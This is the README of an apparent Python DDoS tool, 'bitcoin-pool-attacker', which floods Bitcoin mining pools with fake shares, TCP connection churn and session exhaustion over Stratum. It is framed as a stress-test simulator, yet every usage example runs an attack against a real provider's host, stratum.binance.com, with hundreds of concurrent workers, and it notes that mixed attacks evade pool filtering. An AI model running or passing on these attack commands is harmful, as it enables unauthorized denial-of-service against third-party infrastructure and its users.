# bitcoin-pool-attacker

# 🪙 Bitcoin Mining Pool Attack Simulator

A high-performance, asynchronous Python tool to simulate and execute multiple attack vectors against Bitcoin mining pools over the **Stratum v1** protocol.

Designed for stress-testing, pool capacity benchmarking, and simulated DDoS/share-flood scenarios.

**Author:** Pablo Rotem  
**Website:** [https://pablo-guides.com](https://pablo-guides.com)

---

## 📦 Features

| Attack Method | What It Does | Pool Impact |
|---------------|--------------|-------------|
| `request_flood` | Sends high-volume fake `mining.submit` shares | Forces share validation, DB writes, rate-limit checks |
| `tcp_ddos` | Rapidly opens/closes TCP connections + minimal payload | Exhausts TCP backlog, connection tracking, port resources |
| `session_exhaust` | Cycles `mining.subscribe` → `mining.authorize` | Burns worker/session slots, triggers pool auth logic |
| `mixed` | Randomly blends all payloads | Increases unpredictability, harder for pools to filter |

---

## 🛠️ Installation

No external dependencies required. Built entirely with **Python 3.7+ standard library**.


# Clone or download the repository
git clone https://github.com/watsoncoders/bitcoin-pool-attacker.git
cd bitcoin-pool-attacker

# Run directly (requires Python 3.7+)
python pool_attack.py --help
🚀 Usage Examples
🔹 Request Flooding (Fake Shares)
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method request_flood \
  --workers 500 \
  --duration 30
🔹 TCP DDoS Simulation
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method tcp_ddos \
  --workers 1000 \
  --duration 45
🔹 Session Exhaustion
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method session_exhaust \
  --workers 400 \
  --duration 20
🔹 Mixed Attack (Unpredictable Pressure)
python pool_attack.py \
  --host stratum.binance.com \
  --port 3333 \
  --method mixed \
  --workers 600 \
  --duration 60
⚙️ Arguments
Flag	Type	Default	Description
--host	string	stratum.example.com	Target pool Stratum host
--port	int	3333	Target pool Stratum port
--method	choice	request_flood	Attack vector to use
--workers	int	300	Number of concurrent attack workers
--duration	int	60	Attack duration in seconds
--min_delay	float	0.0	Minimum delay between requests (seconds)
--max_delay	float	0.02	Maximum delay between requests (seconds)
